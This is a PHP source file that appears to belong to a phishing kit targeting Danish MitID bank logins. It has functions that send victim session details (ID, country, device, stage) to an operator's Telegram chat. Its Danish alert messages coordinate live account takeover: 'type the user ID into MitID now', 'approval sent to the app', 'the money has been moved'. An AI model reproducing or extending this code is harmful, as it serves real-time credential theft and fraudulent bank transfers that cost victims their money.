<?php
declare(strict_types=1);

function tg_call(string $method, array $params = []): ?array
{
    if (!TG_ENABLED || str_contains(BOT_TOKEN, '<<<')) { return null; }
    $ch = curl_init('https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT        => TG_TIMEOUT,
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => http_build_query($params),
    ]);
    $res = curl_exec($ch);
    $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
    curl_close($ch);
    if (!is_string($res) || $code !== 200) {
        log_event('tg_error', ['method' => $method, 'code' => $code]);
        return null;
    }
    $json = json_decode($res, true);
    if (!is_array($json) || ($json['ok'] ?? false) !== true) {
        log_event('tg_error', ['method' => $method, 'msg' => substr($res, 0, 250)]);
        return null;
    }
    $result = $json['result'] ?? [];
    return is_array($result) ? $result : [];
}

function tg_raw(string $html): void
{
    if (str_contains(CHAT_ID, '<<<')) { return; }
    tg_call('sendMessage', [
        'chat_id' => CHAT_ID, 'text' => $html,
        'parse_mode' => 'HTML', 'disable_web_page_preview' => 'true',
    ]);
}

function tg_header(array $s, string $title): string
{
    return '<b>' . $title . '</b>'
        . "\n👤 <code>" . e((string) ($s['id'] ?? '')) . '</code>'
        . "\n🌍 " . e((string) ($s['country'] ?? '?')) . ' · ' . e((string) ($s['device'] ?? '?'))
        . "\n🕒 " . e(dk_time((string) ($s['last_seen'] ?? '')))
        . "\n📍 " . e(stage_label((string) ($s['stage'] ?? '')));
}

function tg_event(array $s, string $type, array $ctx = []): void
{
    $title = match ($type) {
        'id_entered' => '🆔 Bruger-ID modtaget — skriv det i MitID nu',
        'app_push'   => '📲 Godkendelse sendt til appen',
        'push_again' => '🔁 Kunden beder om fornyet godkendelse',
        'approved'   => '👍 Godkendt i appen',
        'transfer'   => '💰 Underskrevet — pengene er flyttet',
        'bank_view'  => '📄 Bankbesked åbnet',
        'error'      => '⚠️ Fejl',
        default      => 'ℹ️ ' . $type,
    };
    $msg = tg_header($s, $title);
    foreach ($ctx as $k => $v) {
        $msg .= "\n• <i>" . e((string) $k) . '</i>: <code>' . e((string) $v) . '</code>';
    }
    tg_raw($msg);
}

function tg_find(string $short): ?array
{
    $short = strtolower(trim($short));
    if (preg_match('/^[a-f0-9]{4,32}$/', $short) !== 1) { return null; }
    foreach (sess_all() as $s) {
        if (str_starts_with((string) $s['id'], $short)) { return $s; }
    }
    return null;
}